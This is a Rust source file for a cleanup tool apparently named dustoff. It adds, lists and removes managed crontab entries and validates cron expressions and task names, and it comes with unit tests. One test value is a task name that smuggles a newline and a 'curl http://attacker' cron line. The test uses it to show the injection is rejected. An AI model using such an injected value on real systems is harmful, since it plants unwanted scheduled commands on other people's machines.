use anyhow::{anyhow, Context, Result};
use colored::Colorize;
use std::fs;
use std::io::Write as IoWrite;
use std::path::PathBuf;
use std::process::{Command, Stdio};

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ScheduledJob {
    pub name: String,
    pub cron: String,
    pub args: String,
}

fn get_exe_path() -> String {
    std::env::current_exe()
        .map(|p| p.to_string_lossy().into_owned())
        .unwrap_or_else(|_| "dustoff".to_string())
}

fn quote_shell_arg(arg: &str) -> String {
    if !arg.is_empty()
        && arg
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '/' | '.' | '_' | '-' | ':' | '='))
    {
        return arg.to_string();
    }
    format!("'{}'", arg.replace('\'', "'\\''"))
}

fn format_cron_command(cron: &str, exe_path: &str, args: &str) -> String {
    let exe = quote_shell_arg(exe_path);
    let args = args.trim();
    if args.is_empty() {
        format!("{} {}", cron, exe)
    } else {
        format!("{} {} {}", cron, exe, args)
    }
}

fn split_leading_fields(input: &str, count: usize) -> Option<(String, String)> {
    let mut fields = Vec::with_capacity(count);
    let mut rest = input.trim_start();

    for _ in 0..count {
        if rest.is_empty() {
            return None;
        }
        let end = rest.find(char::is_whitespace).unwrap_or(rest.len());
        fields.push(rest[..end].to_string());
        rest = rest[end..].trim_start();
    }

    Some((fields.join(" "), rest.to_string()))
}

fn split_command_args(command: &str) -> Option<String> {
    let command = command.trim_start();
    if command.is_empty() {
        return None;
    }

    let mut in_single = false;
    let mut in_double = false;
    let mut escaped = false;

    for (idx, ch) in command.char_indices() {
        if escaped {
            escaped = false;
            continue;
        }
        match ch {
            '\\' if !in_single => escaped = true,
            '\'' if !in_double => in_single = !in_single,
            '"' if !in_single => in_double = !in_double,
            c if c.is_whitespace() && !in_single && !in_double => {
                return Some(command[idx..].trim_start().to_string());
            }
            _ => {}
        }
    }

    if in_single || in_double {
        None
    } else {
        Some(String::new())
    }
}

fn crontab_file_override() -> Option<PathBuf> {
    std::env::var_os("DUSTOFF_CRONTAB_FILE")
        .filter(|value| !value.is_empty())
        .map(PathBuf::from)
}

pub fn read_crontab() -> Result<String> {
    if let Some(path) = crontab_file_override() {
        return match fs::read_to_string(&path) {
            Ok(content) => Ok(content),
            Err(err) if err.kind() == std::io::ErrorKind::NotFound => Ok(String::new()),
            Err(err) => Err(anyhow!(
                "Failed to read crontab override {}: {}",
                path.display(),
                err
            )),
        };
    }

    let output = Command::new("crontab").arg("-l").output();

    match output {
        Ok(out) => {
            if out.status.success() {
                Ok(String::from_utf8_lossy(&out.stdout).into_owned())
            } else {
                let stderr = String::from_utf8_lossy(&out.stderr);
                if stderr.contains("no crontab") {
                    Ok(String::new())
                } else {
                    Err(anyhow!("Failed to read crontab: {}", stderr.trim()))
                }
            }
        }
        Err(e) => Err(anyhow!("Could not execute crontab: {}", e)),
    }
}

pub fn write_crontab(content: &str) -> Result<()> {
    if let Some(path) = crontab_file_override() {
        if let Some(parent) = path.parent() {
            fs::create_dir_all(parent).map_err(|err| {
                anyhow!(
                    "Failed to create crontab override directory {}: {}",
                    parent.display(),
                    err
                )
            })?;
        }
        fs::write(&path, content).map_err(|err| {
            anyhow!(
                "Failed to write crontab override {}: {}",
                path.display(),
                err
            )
        })?;
        return Ok(());
    }

    let mut child = Command::new("crontab")
        .arg("-")
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .map_err(|e| anyhow!("Could not execute crontab: {}", e))?;

    if let Some(mut stdin) = child.stdin.take() {
        stdin
            .write_all(content.as_bytes())
            .map_err(|e| anyhow!("Failed to write to crontab stdin: {}", e))?;
    }

    let out = child
        .wait_with_output()
        .map_err(|e| anyhow!("Failed waiting for crontab process: {}", e))?;

    if out.status.success() {
        Ok(())
    } else {
        let stderr = String::from_utf8_lossy(&out.stderr);
        Err(anyhow!("Failed to update crontab: {}", stderr.trim()))
    }
}

/// Bounds for the five standard cron fields: minute, hour, day-of-month,
/// month, day-of-week.
const CRON_FIELD_BOUNDS: [(&str, u32, u32); 5] = [
    ("minute", 0, 59),
    ("hour", 0, 23),
    ("day of month", 1, 31),
    ("month", 1, 12),
    ("day of week", 0, 7),
];

/// Validates one cron field value (a plain number) against its bounds.
fn validate_cron_value(field_name: &str, value: &str, min: u32, max: u32) -> Result<()> {
    let num: u32 = value
        .parse()
        .map_err(|_| anyhow!("Invalid number '{}' in cron {} field", value, field_name))?;
    if !(min..=max).contains(&num) {
        return Err(anyhow!(
            "Cron {} value {} is out of range (expected {}-{})",
            field_name,
            num,
            min,
            max
        ));
    }
    Ok(())
}

/// Validates a single cron field supporting `*`, lists (`a,b`), ranges
/// (`a-b`), and steps (`*/n`, `a-b/n`, `a/n`).
fn validate_cron_field(field_name: &str, field: &str, min: u32, max: u32) -> Result<()> {
    for part in field.split(',') {
        let (range_part, _step) = match part.split_once('/') {
            Some((r, s)) => {
                if s.is_empty() || !s.chars().all(|c| c.is_ascii_digit()) {
                    return Err(anyhow!("Invalid step '{}' in cron {} field", s, field_name));
                }
                (r, s)
            }
            None => (part, ""),
        };
        if range_part == "*" || range_part.is_empty() {
            continue;
        }
        match range_part.split_once('-') {
            Some((lo, hi)) => {
                validate_cron_value(field_name, lo, min, max)?;
                validate_cron_value(field_name, hi, min, max)?;
            }
            None => validate_cron_value(field_name, range_part, min, max)?,
        }
    }
    Ok(())
}

/// Validates a 5-field cron expression semantically (ranges, steps, lists).
fn validate_cron_expression(cron: &str) -> Result<()> {
    let fields: Vec<&str> = cron.split_whitespace().collect();
    if fields.len() != 5 {
        return Err(anyhow!(
            "Cron expression must have exactly 5 fields (e.g., \"0 2 * * *\") or a special shortcut (e.g., \"@reboot\"), found {}",
            fields.len()
        ));
    }
    for ((field_name, min, max), field) in CRON_FIELD_BOUNDS.iter().zip(&fields) {
        validate_cron_field(field_name, field, *min, *max)
            .with_context(|| format!("Invalid cron expression '{}'", cron))?;
    }
    Ok(())
}

pub fn run_schedule_add(name: &str, cron: &str, args: &str) -> Result<()> {
    if name.is_empty()
        || !name
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-')
    {
        return Err(anyhow!(
            "Task name must be non-empty and contain only letters, digits, '_' or '-' (got '{}')",
            name
        ));
    }
    let is_special = matches!(
        cron.trim(),
        "@reboot"
            | "@yearly"
            | "@annually"
            | "@monthly"
            | "@weekly"
            | "@daily"
            | "@midnight"
            | "@hourly"
    );

    if !is_special {
        validate_cron_expression(cron)?;
    }

    let current = read_crontab()?;
    let job = ScheduledJob {
        name: name.to_string(),
        cron: cron.to_string(),
        args: args.to_string(),
    };
    let updated = update_crontab_string(&current, &job);
    write_crontab(&updated)?;
    println!("  ✔ Successfully scheduled task '{}'.", name.cyan().bold());
    Ok(())
}

pub fn run_schedule_remove(name: &str) -> Result<()> {
    let current = read_crontab()?;
    let jobs = parse_crontab_string(&current);
    if !jobs.iter().any(|j| j.name == name) {
        println!(
            "  ⚠ No scheduled task found with name '{}'.",
            name.yellow().bold()
        );
        return Ok(());
    }

    let updated = remove_from_crontab_string(&current, name);
    write_crontab(&updated)?;
    println!(
        "  ✔ Successfully removed scheduled task '{}'.",
        name.cyan().bold()
    );
    Ok(())
}

pub fn run_schedule_list() -> Result<()> {
    let current = read_crontab()?;
    let jobs = parse_crontab_string(&current);

    if jobs.is_empty() {
        println!("{}", "No scheduled dustoff tasks found.".yellow());
        return Ok(());
    }

    println!("\n⏰ {}", "Scheduled Cleanup Tasks".bold().cyan());
    println!("{}", "─".repeat(50).dimmed());

    for job in jobs {
        println!("{} {}", "●".cyan(), job.name.bold().green());
        println!("   {}  {}", "schedule: ".dimmed(), job.cron.yellow());
        println!("   {}  {}\n", "arguments:".dimmed(), job.args.dimmed());
    }

    println!("{}", "─".repeat(50).dimmed());
    Ok(())
}

/// Parses the crontab string and extracts any active dustoff-managed jobs.
pub fn parse_crontab_string(content: &str) -> Vec<ScheduledJob> {
    let mut jobs = Vec::new();
    let lines: Vec<&str> = content.lines().collect();
    let mut i = 0;

    while i < lines.len() {
        let line = lines[i].trim();
        if line.starts_with("# >>> DUSTOFF START: ") && line.ends_with(" >>>") {
            if let Some(name) = line
                .strip_prefix("# >>> DUSTOFF START: ")
                .and_then(|s| s.strip_suffix(" >>>"))
            {
                let name = name.to_string();
                if i + 1 < lines.len() {
                    let cmd_line = lines[i + 1].trim();
                    let parsed = if cmd_line.starts_with('@') {
                        split_leading_fields(cmd_line, 1)
                    } else {
                        split_leading_fields(cmd_line, 5)
                    };

                    if let Some((cron, command)) = parsed {
                        if let Some(args) = split_command_args(&command) {
                            jobs.push(ScheduledJob { name, cron, args });
                        }
                    }
                }
            }
        }
        i += 1;
    }
    jobs
}

/// Updates the crontab string, replacing an existing job of the same name or appending a new one.
pub fn update_crontab_string(content: &str, job: &ScheduledJob) -> String {
    let exe_path = get_exe_path();
    let start_marker = format!("# >>> DUSTOFF START: {} >>>", job.name);
    let end_marker = format!("# <<< DUSTOFF END: {} <<<", job.name);
    let command = format_cron_command(&job.cron, &exe_path, &job.args);
    let new_block = format!(
        "{}
{}
{}",
        start_marker, command, end_marker
    );

    let lines: Vec<&str> = content.lines().collect();
    let mut output = Vec::new();
    let mut in_block = false;
    let mut replaced = false;

    let mut i = 0;
    while i < lines.len() {
        let line = lines[i].trim();
        if line == start_marker {
            in_block = true;
            output.push(new_block.as_str());
            replaced = true;
            i += 1;
            continue;
        }
        if line == end_marker {
            in_block = false;
            i += 1;
            continue;
        }
        if in_block {
            i += 1;
            continue;
        }
        output.push(lines[i]);
        i += 1;
    }

    if !replaced {
        let mut result = content.trim_end().to_string();
        if !result.is_empty() {
            result.push('\n');
        }
        result.push_str(&new_block);
        result.push('\n');
        result
    } else {
        let mut result = output.join("\n");
        if !result.is_empty() {
            result.push('\n');
        }
        result
    }
}

/// Removes a scheduled job from the crontab string by name.
pub fn remove_from_crontab_string(content: &str, name: &str) -> String {
    let start_marker = format!("# >>> DUSTOFF START: {} >>>", name);
    let end_marker = format!("# <<< DUSTOFF END: {} <<<", name);

    let lines: Vec<&str> = content.lines().collect();
    let mut output = Vec::new();
    let mut in_block = false;

    let mut i = 0;
    while i < lines.len() {
        let line = lines[i].trim();
        if line == start_marker {
            in_block = true;
            i += 1;
            continue;
        }
        if line == end_marker {
            in_block = false;
            i += 1;
            continue;
        }
        if in_block {
            i += 1;
            continue;
        }
        output.push(lines[i]);
        i += 1;
    }

    let mut result = output.join("\n");
    if !result.is_empty() {
        result.push('\n');
    }
    result
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_parse_crontab() {
        let sample = r#"
# Some user comments
0 5 * * 1 echo "hello"
# >>> DUSTOFF START: weekly_clean >>>
0 9 * * 1 /usr/bin/dustoff clean -y --older-than 14d
# <<< DUSTOFF END: weekly_clean <<<
# Another comment
"#;
        let jobs = parse_crontab_string(sample);
        assert_eq!(jobs.len(), 1);
        assert_eq!(jobs[0].name, "weekly_clean");
        assert_eq!(jobs[0].cron, "0 9 * * 1");
        assert_eq!(jobs[0].args, "clean -y --older-than 14d");
    }

    #[test]
    fn test_add_new_job() {
        let initial = "0 5 * * 1 echo \"hello\"\n";
        let job = ScheduledJob {
            name: "nightly".to_string(),
            cron: "0 2 * * *".to_string(),
            args: "clean -y --path /tmp".to_string(),
        };
        let updated = update_crontab_string(initial, &job);
        assert!(updated.contains("# >>> DUSTOFF START: nightly >>>"));
        assert!(updated.contains("0 2 * * *"));
        assert!(updated.contains("clean -y --path /tmp"));
        assert!(updated.contains("# <<< DUSTOFF END: nightly <<<"));
        assert!(updated.starts_with("0 5 * * 1 echo \"hello\""));
    }

    #[test]
    fn test_update_existing_job() {
        let initial = r#"0 5 * * 1 echo "hello"
# >>> DUSTOFF START: nightly >>>
0 2 * * * /usr/bin/dustoff clean -y --path /tmp
# <<< DUSTOFF END: nightly <<<
# Other comment
"#;
        let job = ScheduledJob {
            name: "nightly".to_string(),
            cron: "0 4 * * *".to_string(),
            args: "clean -y".to_string(),
        };
        let updated = update_crontab_string(initial, &job);
        assert!(updated.contains("0 4 * * *"));
        assert!(updated.contains("clean -y"));
        assert!(!updated.contains("clean -y --path /tmp"));
        assert!(updated.contains("# Other comment"));
    }

    #[test]
    fn test_remove_job() {
        let initial = r#"0 5 * * 1 echo "hello"
# >>> DUSTOFF START: nightly >>>
0 2 * * * /usr/bin/dustoff clean -y --path /tmp
# <<< DUSTOFF END: nightly <<<
# Other comment
"#;
        let updated = remove_from_crontab_string(initial, "nightly");
        assert!(!updated.contains("nightly"));
        assert!(updated.contains("0 5 * * 1 echo \"hello\""));
        assert!(updated.contains("# Other comment"));
    }

    #[test]
    fn test_special_cron_shortcuts() {
        let sample = r#"
# Some user comments
# >>> DUSTOFF START: boot_clean >>>
@reboot /usr/bin/dustoff clean -y --older-than 7d
# <<< DUSTOFF END: boot_clean <<<
"#;
        let jobs = parse_crontab_string(sample);
        assert_eq!(jobs.len(), 1);
        assert_eq!(jobs[0].name, "boot_clean");
        assert_eq!(jobs[0].cron, "@reboot");
        assert_eq!(jobs[0].args, "clean -y --older-than 7d");
    }

    #[test]
    fn test_parse_crontab_preserves_quoted_arguments() {
        let sample = r#"
# >>> DUSTOFF START: spaced >>>
0 2 * * * '/opt/my tools/dustoff' clean -y --path '/tmp/my project'
# <<< DUSTOFF END: spaced <<<
"#;
        let jobs = parse_crontab_string(sample);
        assert_eq!(jobs.len(), 1);
        assert_eq!(jobs[0].cron, "0 2 * * *");
        assert_eq!(jobs[0].args, "clean -y --path '/tmp/my project'");
    }

    #[test]
    fn test_format_cron_command_quotes_executable_path() {
        let line = format_cron_command("0 2 * * *", "/opt/my tools/dustoff", "clean -y");
        assert_eq!(line, "0 2 * * * '/opt/my tools/dustoff' clean -y");
    }

    #[test]
    fn test_add_rejects_invalid_names() {
        for bad in [
            "",
            "evil\n0 * * * * curl http://attacker",
            "has space",
            "semi;colon",
            "pipe|name",
        ] {
            let err = run_schedule_add(bad, "0 2 * * *", "clean -y")
                .expect_err("invalid name must be rejected");
            assert!(
                err.to_string().contains("Task name"),
                "unexpected error for {bad:?}: {err}"
            );
        }
    }

    #[test]
    fn test_validate_cron_expression_accepts_valid_forms() {
        for good in [
            "0 0 * * 0",
            "*/15 * * * *",
            "30 4 1,15 * 1-5",
            "5-10 * * * *",
            "0 22 * * 1-5/2",
            "59 23 31 12 7",
        ] {
            assert!(
                validate_cron_expression(good).is_ok(),
                "'{good}' should be valid"
            );
        }
    }

    #[test]
    fn test_validate_cron_expression_rejects_out_of_range() {
        let cases = [
            ("99 99 * * *", "minute"),
            ("0 25 * * *", "hour"),
            ("* * 32 * *", "day of month"),
            ("* * * 13 *", "month"),
            ("60 * * * *", "minute"),
        ];
        for (bad, field) in cases {
            let err = validate_cron_expression(bad)
                .expect_err("out-of-range expression must be rejected");
            let rendered = format!("{err:#}");
            assert!(
                rendered.contains(field),
                "unexpected error for {bad:?}: {rendered}"
            );
        }
    }

    #[test]
    fn test_validate_cron_expression_rejects_garbage() {
        for bad in ["a b c d e", "*/x * * * *", "1-2-3 * * * *", "* * * * */-1"] {
            assert!(
                validate_cron_expression(bad).is_err(),
                "'{bad}' should be rejected"
            );
        }
        // Wrong field count is still caught.
        assert!(validate_cron_expression("0 2 * *").is_err());
    }
}
